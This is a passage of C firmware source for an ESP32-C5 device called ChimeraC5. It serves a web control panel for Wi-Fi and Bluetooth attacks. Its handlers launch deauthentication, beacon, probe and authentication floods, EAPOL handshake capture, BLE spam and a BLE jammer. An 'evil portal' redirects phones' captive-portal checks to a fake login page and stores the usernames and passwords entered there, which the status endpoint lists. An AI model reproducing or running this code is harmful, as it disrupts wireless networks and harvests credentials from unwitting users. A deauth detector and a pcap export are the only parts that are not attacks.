        if (form_get(body, "interval", val, sizeof(val))) interval = strtol(val, NULL, 10);
        if (form_get(body, "secs", val, sizeof(val))) secs = strtol(val, NULL, 10);
        if (ch < 1 || ch > 13 || (mode != 0 && mode != 1) ||
            interval < 1 || interval > 1000 || secs < 0 || secs > 3600) {
            return reply_bad(req, "probeflood params");
        }
        mod_probeflood_configure((uint8_t)ch, (uint8_t)mode, (uint16_t)interval, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.probeflood");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "authflood") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        uint8_t bssid[6];
        if (!form_get(body, "bssid", val, sizeof(val)) || !chimera_mac_parse(val, bssid)) {
            return reply_bad(req, "bssid");
        }
        long ch = 1, band = 0, secs = 30;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (form_get(body, "band", val, sizeof(val))) band = strtol(val, NULL, 10);
        if (form_get(body, "secs", val, sizeof(val))) secs = strtol(val, NULL, 10);
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)(band ? 1 : 0), (uint8_t)ch)) {
            return reply_bad(req, "ch/band");
        }
        if (secs < 0 || secs > 3600) {
            return reply_bad(req, "secs");
        }
        mod_authflood_configure(bssid, (uint8_t)ch, band ? 1 : 0, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.authflood");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "portal") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        return reply_err(req, mod_evilportal_start());
    }

    if (strcmp(tool, "eapol") == 0) {
        uint8_t bssid[6];
        if (!form_get(body, "bssid", val, sizeof(val)) || !chimera_mac_parse(val, bssid)) {
            return reply_bad(req, "bssid");
        }
        long ch = 6, band = 0, secs = 30;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (form_get(body, "band", val2, sizeof(val2))) band = strtol(val2, NULL, 10);
        if (form_get(body, "secs", val2, sizeof(val2))) secs = strtol(val2, NULL, 10);
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)(band ? 1 : 0), (uint8_t)ch)) {
            return reply_bad(req, "ch/band");
        }
        if (secs < 1 || secs > 3600) {
            return reply_bad(req, "secs");
        }
        mod_eapol_configure(bssid, (uint8_t)ch, band ? 1 : 0, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.eapol");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "detect") == 0 || strcmp(tool, "monitor") == 0) {
        long ch = 0;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (ch < 0 || ch > 13) {
            return reply_bad(req, "ch");
        }
        mod_monitor_configure_channel((uint8_t)ch);
        const chimera_tool_t *t = chimera_tool_find(strcmp(tool, "detect") == 0 ? "detect.deauth" : "wifi.monitor");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "blespam") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        long mode = 0, secs = 30;
        if (form_get(body, "mode", val, sizeof(val))) mode = strtol(val, NULL, 10);
        if (form_get(body, "secs", val2, sizeof(val2))) secs = strtol(val2, NULL, 10);
        if (mode < 0 || mode > 6 || secs < 0 || secs > 3600) {
            return reply_bad(req, "blespam params");
        }
        mod_ble_spam_configure((uint8_t)mode, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("ble.spam");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "ibeacon") == 0 || strcmp(tool, "eddystone") == 0 ||
        strcmp(tool, "connectflood") == 0 || strcmp(tool, "drop") == 0 ||
        strcmp(tool, "jammer") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        long secs = 30;
        if (form_get(body, "secs", val2, sizeof(val2))) secs = strtol(val2, NULL, 10);
        if (secs < 0 || secs > 3600) {
            return reply_bad(req, "params");
        }
        mod_ble_extra_mode_t m = MOD_BLE_EXTRA_IBEACON;
        if (strcmp(tool, "eddystone") == 0) {
            m = MOD_BLE_EXTRA_EDDYSTONE;
        } else if (strcmp(tool, "connectflood") == 0) {
            m = MOD_BLE_EXTRA_CONNECT;
        } else if (strcmp(tool, "drop") == 0) {
            m = MOD_BLE_EXTRA_DROP;
        } else if (strcmp(tool, "jammer") == 0) {
            m = MOD_BLE_EXTRA_JAMMER;
        }
        mod_ble_extra_configure(m, (uint16_t)secs);
        return reply_err(req, mod_ble_extra_start(m));
    }

    return reply_bad(req, "tool");
}

static esp_err_t attack_stop_post(httpd_req_t *req)
{
    char body[128];
    int r = read_body(req, body, sizeof(body));
    httpd_resp_set_type(req, "application/json");
    if (r < 0) {
        httpd_resp_set_status(req, "400 Bad Request");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"recv failed\"}");
    }
    char tool[16];
    if (!form_get(body, "tool", tool, sizeof(tool))) {
        return reply_bad(req, "tool");
    }
    esp_err_t err = ESP_ERR_INVALID_ARG;
    if (strcmp(tool, "deauth") == 0) {
        err = mod_deauth_stop();
    } else if (strcmp(tool, "beacon") == 0) {
        err = mod_beacon_stop();
    } else if (strcmp(tool, "probeflood") == 0) {
        err = mod_probeflood_stop();
    } else if (strcmp(tool, "authflood") == 0) {
        err = mod_authflood_stop();
    } else if (strcmp(tool, "portal") == 0) {
        err = mod_evilportal_stop();
    } else if (strcmp(tool, "eapol") == 0 || strcmp(tool, "detect") == 0 || strcmp(tool, "monitor") == 0) {
        err = mod_monitor_stop();
    } else if (strcmp(tool, "blespam") == 0) {
        err = mod_ble_spam_stop();
    } else if (strcmp(tool, "ibeacon") == 0 || strcmp(tool, "eddystone") == 0 ||
               strcmp(tool, "connectflood") == 0 || strcmp(tool, "drop") == 0 ||
               strcmp(tool, "jammer") == 0) {
        err = mod_ble_extra_stop();
    } else if (strcmp(tool, "spectrum") == 0) {
        const chimera_tool_t *t = chimera_tool_find("wifi.spectrum");
        err = (t != NULL && t->stop != NULL) ? t->stop() : ESP_ERR_NOT_FOUND;
    } else if (strcmp(tool, "scan") == 0) {
        const chimera_tool_t *t = chimera_tool_find("wifi.scan");
        err = (t != NULL && t->stop != NULL) ? t->stop() : ESP_ERR_NOT_FOUND;
    } else if (strcmp(tool, "blescan") == 0) {
        const chimera_tool_t *t = chimera_tool_find("ble.scan");
        err = (t != NULL && t->stop != NULL) ? t->stop() : ESP_ERR_NOT_FOUND;
    } else {
        return reply_bad(req, "tool");
    }
    return reply_err(req, err);
}

static esp_err_t spectrum_get(httpd_req_t *req)
{
    (void)req;
    mod_spectrum_status_t sp;
    mod_spectrum_get_status(&sp);
    cw_t w;
    cw_begin(&w, req, "application/json");
    cw_printf(&w, "{\"running\":%s,\"done\":%s,\"total\":%lu,\"bins\":[",
              sp.running ? "true" : "false", sp.done ? "true" : "false",
              (unsigned long)sp.total);
    for (int i = 0; i < MOD_SPECTRUM_BINS; i++) {
        cw_printf(&w, "%s%u", i ? "," : "", (unsigned)sp.bins[i]);
    }
    cw_printf(&w, "]");
    cw_end_json(&w);
    return ESP_OK;
}

static esp_err_t attack_status_get(httpd_req_t *req)
{
    cw_t w;
    cw_begin(&w, req, "application/json");

    const char *owner = chimera_radio_owner();
    cw_printf(&w, "{\"radio\":\"%s\",", owner != NULL ? owner : "");

    mod_deauth_status_t d;
    mod_deauth_get_status(&d);
    cw_printf(&w, "\"deauth\":{\"running\":%s,\"done\":%s,\"sent\":%lu,\"failed\":%lu,\"last_err\":%d},",
              d.running ? "true" : "false", d.done ? "true" : "false",
              (unsigned long)d.sent, (unsigned long)d.failed, (int)d.last_err);

    mod_beacon_status_t b;
    mod_beacon_get_status(&b);
    cw_printf(&w, "\"beacon\":{\"running\":%s,\"done\":%s,\"sent\":%lu,\"failed\":%lu},",
              b.running ? "true" : "false", b.done ? "true" : "false",
              (unsigned long)b.sent, (unsigned long)b.failed);

    mod_probeflood_status_t pf;
    mod_probeflood_get_status(&pf);
    cw_printf(&w, "\"probeflood\":{\"running\":%s,\"done\":%s,\"sent\":%lu,\"failed\":%lu},",
              pf.running ? "true" : "false", pf.done ? "true" : "false",
              (unsigned long)pf.sent, (unsigned long)pf.failed);

    mod_authflood_status_t af;
    mod_authflood_get_status(&af);
    cw_printf(&w, "\"authflood\":{\"running\":%s,\"done\":%s,\"cooling\":%s,\"sent\":%lu,\"failed\":%lu,\"last_err\":%d},",
              af.running ? "true" : "false", af.done ? "true" : "false",
              af.cooling ? "true" : "false",
              (unsigned long)af.sent, (unsigned long)af.failed, (int)af.last_err);

    mod_evilportal_status_t p;
    mod_evilportal_get_status(&p);
    cw_printf(&w, "\"portal\":{\"running\":%s,\"dns\":%lu,\"http\":%lu,\"creds\":[",
              p.running ? "true" : "false", (unsigned long)p.dns_queries, (unsigned long)p.http_hits);
    int cn = mod_evilportal_cred_count();
    for (int i = 0; i < cn; i++) {
        mod_evilportal_cred_t c;
        if (!mod_evilportal_get_cred(i, &c)) {
            continue;
        }
        char u[33 * 6 + 1];
        char pw[33 * 6 + 1];
        json_escape(c.user, u, sizeof(u));
        json_escape(c.pass, pw, sizeof(pw));
        cw_printf(&w, "%s{\"user\":\"%s\",\"pass\":\"%s\"}", i > 0 ? "," : "", u, pw);
    }
    cw_printf(&w, "]},");

    mod_eapol_info_t e;
    mod_eapol_get_status(&e);
    mod_monitor_stats_t ms;
    mod_monitor_get_stats(&ms);
    cw_printf(&w, "\"eapol\":{\"running\":%s,\"done\":%s,\"m1\":%s,\"m2\":%s,\"m3\":%s,\"m4\":%s,"
                  "\"complete\":%s,\"frames\":%lu},",
              e.running ? "true" : "false", e.done ? "true" : "false",
              e.m1 ? "true" : "false", e.m2 ? "true" : "false",
              e.m3 ? "true" : "false", e.m4 ? "true" : "false",
              e.complete ? "true" : "false", (unsigned long)e.frames);

    cw_printf(&w, "\"detect\":{\"running\":%s,\"list\":[",
              (ms.running && ms.mode == MOD_MON_DETECT) ? "true" : "false");
    mod_detect_entry_t ents[MOD_DETECT_MAX];
    int dn = mod_detect_get_entries(ents, MOD_DETECT_MAX);
    for (int i = 0; i < dn; i++) {
        char bssid[18];
        chimera_mac_fmt(ents[i].bssid, bssid);
        cw_printf(&w, "%s{\"bssid\":\"%s\",\"ch\":%u,\"rssi\":%d,\"count\":%lu,\"type\":\"%s\",\"reason\":%u}",
                  i > 0 ? "," : "", bssid, (unsigned)ents[i].channel, (int)ents[i].rssi,
                  (unsigned long)ents[i].count,
                  ents[i].last_type == 0 ? "deauth" : "disassoc",
                  (unsigned)ents[i].last_reason);
    }
    cw_printf(&w, "]},");

    cw_printf(&w, "\"monitor\":{\"running\":%s,\"mode\":%u,\"ch\":%u,\"total\":%lu,\"mgmt\":%lu,"
                  "\"ctrl\":%lu,\"data\":%lu,\"beacon\":%lu,\"probe\":%lu,\"deauth\":%lu,"
                  "\"disassoc\":%lu,\"eapol\":%lu,\"pcap\":%d},",
              (ms.running && ms.mode == MOD_MON_MONITOR) ? "true" : "false",
              (unsigned)ms.mode, (unsigned)ms.channel,
              (unsigned long)ms.total, (unsigned long)ms.mgmt, (unsigned long)ms.ctrl,
              (unsigned long)ms.data, (unsigned long)ms.beacon, (unsigned long)ms.probe_req,
              (unsigned long)ms.deauth, (unsigned long)ms.disassoc, (unsigned long)ms.eapol_frames,
              mod_monitor_pcap_count());

    mod_ble_spam_status_t bs;
    mod_ble_spam_get_status(&bs);
    cw_printf(&w, "\"blespam\":{\"running\":%s,\"done\":%s,\"sent\":%lu,\"errors\":%lu},",
              bs.running ? "true" : "false", bs.done ? "true" : "false",
              (unsigned long)bs.sent, (unsigned long)bs.errors);

    static const char *const bx_keys[MOD_BLE_EXTRA_MODE_COUNT] = { "ibeacon", "eddystone", "connectflood", "drop", "jammer" };
    for (int i = 0; i < MOD_BLE_EXTRA_MODE_COUNT; i++) {
        mod_ble_extra_status_t xs;
        mod_ble_extra_get_status((mod_ble_extra_mode_t)i, &xs);
        cw_printf(&w, "\"%s\":{\"running\":%s,\"done\":%s,\"sent\":%lu,\"errors\":%lu,\"events\":%lu}%s",
                  bx_keys[i], xs.running ? "true" : "false", xs.done ? "true" : "false",
                  (unsigned long)xs.sent, (unsigned long)xs.errors, (unsigned long)xs.events,
                  (i == MOD_BLE_EXTRA_MODE_COUNT - 1) ? "" : ",");
    }

    cw_end_json(&w);
    return ESP_OK;
}

/* ---------------- Evil Portal 页面与 Captive Portal 探测 ---------------- */

static esp_err_t portal_get(httpd_req_t *req)
{
    if (!mod_evilportal_is_running()) {
        httpd_resp_set_status(req, "404 Not Found");
        httpd_resp_set_type(req, "text/plain");
        return httpd_resp_sendstr(req, "portal not active");
    }
    mod_evilportal_note_http();
    httpd_resp_set_type(req, "text/html; charset=utf-8");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_sendstr(req, mod_evilportal_page_html());
}

static esp_err_t portal_login_post(httpd_req_t *req)
{
    char body[256];
    int r = read_body(req, body, sizeof(body));
    httpd_resp_set_type(req, "text/html; charset=utf-8");
    if (r < 0) {
        httpd_resp_set_status(req, "400 Bad Request");
        return httpd_resp_sendstr(req, "bad request");
    }
    if (!mod_evilportal_is_running()) {
        httpd_resp_set_status(req, "404 Not Found");
        return httpd_resp_sendstr(req, "portal not active");
    }
    char user[64] = "";
    char pass[64] = "";
    (void)form_get(body, "user", user, sizeof(user));
    (void)form_get(body, "pass", pass, sizeof(pass));
    mod_evilportal_note_http();
    (void)mod_evilportal_submit(user, pass);
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_sendstr(req, mod_evilportal_ok_html());
}

/* iOS / Android / Windows / Firefox 的 Captive Portal 探测路径：302 跳到门户页 */
static esp_err_t captive_get(httpd_req_t *req)
{
    if (!mod_evilportal_is_running()) {
        httpd_resp_set_status(req, "404 Not Found");
        httpd_resp_set_type(req, "text/plain");
        return httpd_resp_sendstr(req, "not found");
    }
    mod_evilportal_note_http();
    httpd_resp_set_status(req, "302 Found");
    httpd_resp_set_hdr(req, "Location", "http://192.168.4.1/portal");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, NULL, 0);
}


/* ---------------- 桌面控制软件下载（设备 WebUI 提供，替代 C5 无法实现的 USB MSC） ---------------- */

static esp_err_t send_embedded_chunked(httpd_req_t *req, const char *start, const char *end,
                                       const char *type, const char *cache, const char *disp)
{
    httpd_resp_set_type(req, type);
    httpd_resp_set_hdr(req, "Cache-Control", cache);
    if (disp != NULL) {
        httpd_resp_set_hdr(req, "Content-Disposition", disp);
    }
    const size_t total = (size_t)(end - start);
    const size_t chunk = 2048;
    for (size_t off = 0; off < total; off += chunk) {
        size_t n = (total - off < chunk) ? (total - off) : chunk;
        if (httpd_resp_send_chunk(req, start + off, n) != ESP_OK) {
            return ESP_FAIL;
        }
    }
    return httpd_resp_send_chunk(req, NULL, 0);
}

static esp_err_t download_tool_get(httpd_req_t *req)
{
    return send_embedded_chunked(req, _binary_chimera_ctl_py_start, _binary_chimera_ctl_py_end,
                                 "text/x-python; charset=utf-8", "no-cache",
                                 "attachment; filename=\"chimera_ctl.py\"");
}

static esp_err_t download_readme_get(httpd_req_t *req)
{
    return send_embedded_chunked(req, _binary_desktop_readme_txt_start, _binary_desktop_readme_txt_end,
                                 "text/plain; charset=utf-8", "no-cache",
                                 "attachment; filename=\"README.txt\"");
}

static esp_err_t download_page_get(httpd_req_t *req)
{
    static const char page[] =
        "<!doctype html><html lang=\"zh-CN\"><head><meta charset=\"utf-8\">"
        "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
        "<title>ChimeraC5 Download</title>"
        "<style>body{background:#101216;color:#e6e9ef;font:14px/1.7 system-ui;padding:18px}"
        "a{color:#3cc8ff}code{color:#4ade80}.dim{color:#8b93a3;font-size:12.5px}</style></head><body>"
        "<h2>ChimeraC5 桌面控制软件</h2><ul>"
        "<li><a href=\"/download/chimera_ctl.py\" download>chimera_ctl.py</a> — "
        "Windows / Linux / macOS 串口 GUI（单文件，仅依赖 Python 标准库 + tkinter，无需 pyserial）</li>"
        "<li><a href=\"/download/README.txt\" download>README.txt</a> — 运行、打包 exe、连接步骤说明</li>"
        "</ul>"
        "<p class=\"dim\">ESP32-C5 只有 USB Serial/JTAG（无 USB OTG），不能枚举成只读 U 盘；"
        "因此控制软件由设备 WebUI 提供下载。USB 串口即控制通道（115200 8N1）。<br>"
        "Windows 直接运行 chimera_ctl.py 需 Python 3；或用仓库内 build_windows.bat 生成 "
        "ChimeraC5-Control.exe。</p></body></html>";
    httpd_resp_set_type(req, "text/html; charset=utf-8");
    httpd_resp_set_hdr(req, "Cache-Control", "no-cache");
    return httpd_resp_sendstr(req, page);
}


/* ---------------- PCAP 抓包下载（wifi.monitor 的环形缓冲 → 标准 pcap 文件） ---------------- */

static void put_le32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)(v & 0xff);
    p[1] = (uint8_t)((v >> 8) & 0xff);
    p[2] = (uint8_t)((v >> 16) & 0xff);
    p[3] = (uint8_t)((v >> 24) & 0xff);
}

static esp_err_t pcap_get(httpd_req_t *req)
{
    int n = mod_monitor_pcap_count();
    httpd_resp_set_type(req, "application/vnd.tcpdump.pcap");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    httpd_resp_set_hdr(req, "Content-Disposition", "attachment; filename=\"chimera-c5.pcap\"");

    /* pcap 全局头：magic 0xa1b2c3d4 / v2.4 / snaplen 240 / linktype 105 (IEEE 802.11) */
    static const uint8_t gh[24] = {
        0xd4, 0xc3, 0xb2, 0xa1, 0x02, 0x00, 0x04, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0xf0, 0x00, 0x00, 0x00, 0x69, 0x00, 0x00, 0x00
    };
    if (httpd_resp_send_chunk(req, (const char *)gh, sizeof(gh)) != ESP_OK) {
        return ESP_FAIL;
    }

    mod_monitor_pcap_frame_t f;
    for (int i = 0; i < n; i++) {
        if (!mod_monitor_pcap_copy(i, &f)) {
            continue;
        }
        uint8_t rh[16];
        put_le32(&rh[0], f.ts_sec);
        put_le32(&rh[4], f.ts_usec);
        put_le32(&rh[8], f.cap_len);
        put_le32(&rh[12], f.orig_len);
        if (httpd_resp_send_chunk(req, (const char *)rh, sizeof(rh)) != ESP_OK) {
            return ESP_FAIL;
        }
        if (f.cap_len > 0 && httpd_resp_send_chunk(req, (const char *)f.data, f.cap_len) != ESP_OK) {
            return ESP_FAIL;
        }
    }
    return httpd_resp_send_chunk(req, NULL, 0);
}

/* ---------------- 启动 ---------------- */

esp_err_t webui_start(void)
{
    if (s_server != NULL) {
        return ESP_OK;
    }

    esp_err_t err = radio_core_init();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "radio_core_init failed: %s", esp_err_to_name(err));
        return err;
    }

    (void)sysmon_start();

    chimera_settings_t cfg;
    chimera_settings_load(&cfg);

    uint8_t mac[6] = {0};
    esp_wifi_get_mac(WIFI_IF_STA, mac);
    char auto_ssid[24];
    snprintf(auto_ssid, sizeof(auto_ssid), "ChimeraC5-%02X%02X", mac[4], mac[5]);

    const char *ssid = (cfg.ap_ssid[0] != '\0') ? cfg.ap_ssid : auto_ssid;
    copy_str(s_ap_ssid, sizeof(s_ap_ssid), ssid);

    radio_ap_auth_t ap_auth = RADIO_AP_AUTH_WPA2_WPA3_PSK;
    (void)radio_core_ap_auth_from_name(cfg.ap_auth, &ap_auth);
    copy_str(s_ap_auth_name, sizeof(s_ap_auth_name), radio_core_ap_auth_name(ap_auth));

    err = radio_core_start_ap(ssid, cfg.ap_pass, cfg.ap_channel, ap_auth,
                              cfg.ap_max_conn, cfg.ap_hidden != 0);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "start softap failed: %s", esp_err_to_name(err));
        return err;
    }

    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.max_uri_handlers = 36;
    config.stack_size = 10240;
    config.lru_purge_enable = true;

    err = httpd_start(&s_server, &config);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "httpd_start failed: %s", esp_err_to_name(err));
        s_server = NULL;
        return err;
    }

    static const httpd_uri_t uris[] = {
        { .uri = "/",                   .method = HTTP_GET,  .handler = index_get },
        { .uri = "/style.css",          .method = HTTP_GET,  .handler = css_get },
        { .uri = "/app.js",             .method = HTTP_GET,  .handler = js_get },
        { .uri = "/favicon.ico",        .method = HTTP_GET,  .handler = favicon_get },
        { .uri = "/api/sysinfo",        .method = HTTP_GET,  .handler = sysinfo_get },
        { .uri = "/api/results",        .method = HTTP_GET,  .handler = results_get },
        { .uri = "/api/scan",           .method = HTTP_POST, .handler = scan_post },
        { .uri = "/api/scan/stop",      .method = HTTP_POST, .handler = scan_stop_post },
        { .uri = "/api/ble/results",    .method = HTTP_GET,  .handler = ble_results_get },
        { .uri = "/api/ble/scan",       .method = HTTP_POST, .handler = ble_scan_post },
        { .uri = "/api/ble/stop",       .method = HTTP_POST, .handler = ble_stop_post },
        { .uri = "/api/settings",       .method = HTTP_GET,  .handler = settings_get },
        { .uri = "/api/settings",       .method = HTTP_POST, .handler = settings_post },
        { .uri = "/api/settings/reset", .method = HTTP_POST, .handler = settings_reset_post },
        { .uri = "/api/info",           .method = HTTP_GET,  .handler = info_get },
        { .uri = "/api/reboot",         .method = HTTP_POST, .handler = reboot_post },
        { .uri = "/api/attack/status",  .method = HTTP_GET,  .handler = attack_status_get },
        { .uri = "/api/spectrum",       .method = HTTP_GET,  .handler = spectrum_get },
        { .uri = "/api/attack/start",   .method = HTTP_POST, .handler = attack_start_post },
        { .uri = "/api/attack/stop",    .method = HTTP_POST, .handler = attack_stop_post },
        { .uri = "/portal",             .method = HTTP_GET,  .handler = portal_get },
        { .uri = "/portal/login",       .method = HTTP_POST, .handler = portal_login_post },
        { .uri = "/generate_204",       .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/gen_204",            .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/hotspot-detect.html",.method = HTTP_GET,  .handler = captive_get },
        { .uri = "/library/test/success.html", .method = HTTP_GET, .handler = captive_get },
        { .uri = "/connecttest.txt",    .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/ncsi.txt",           .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/canonical.html",     .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/success.txt",        .method = HTTP_GET,  .handler = captive_get },
        { .uri = "/download",           .method = HTTP_GET,  .handler = download_page_get },
        { .uri = "/download/chimera_ctl.py", .method = HTTP_GET, .handler = download_tool_get },
        { .uri = "/download/README.txt",.method = HTTP_GET,  .handler = download_readme_get },
        { .uri = "/api/pcap",           .method = HTTP_GET,  .handler = pcap_get },
    };
    for (size_t i = 0; i < sizeof(uris) / sizeof(uris[0]); i++) {
        httpd_register_uri_handler(s_server, &uris[i]);
    }

    ESP_LOGI(TAG, "WebUI ready: join Wi-Fi \"%s\" (auth %s, pass %s), open http://192.168.4.1/",
             s_ap_ssid, s_ap_auth_name, cfg.ap_pass);
    printf("WebUI: 连接 Wi-Fi \"%s\"（加密 %s，密码 %s）后访问 http://192.168.4.1/\n",
           s_ap_ssid, s_ap_auth_name, cfg.ap_pass);
    return ESP_OK;
}
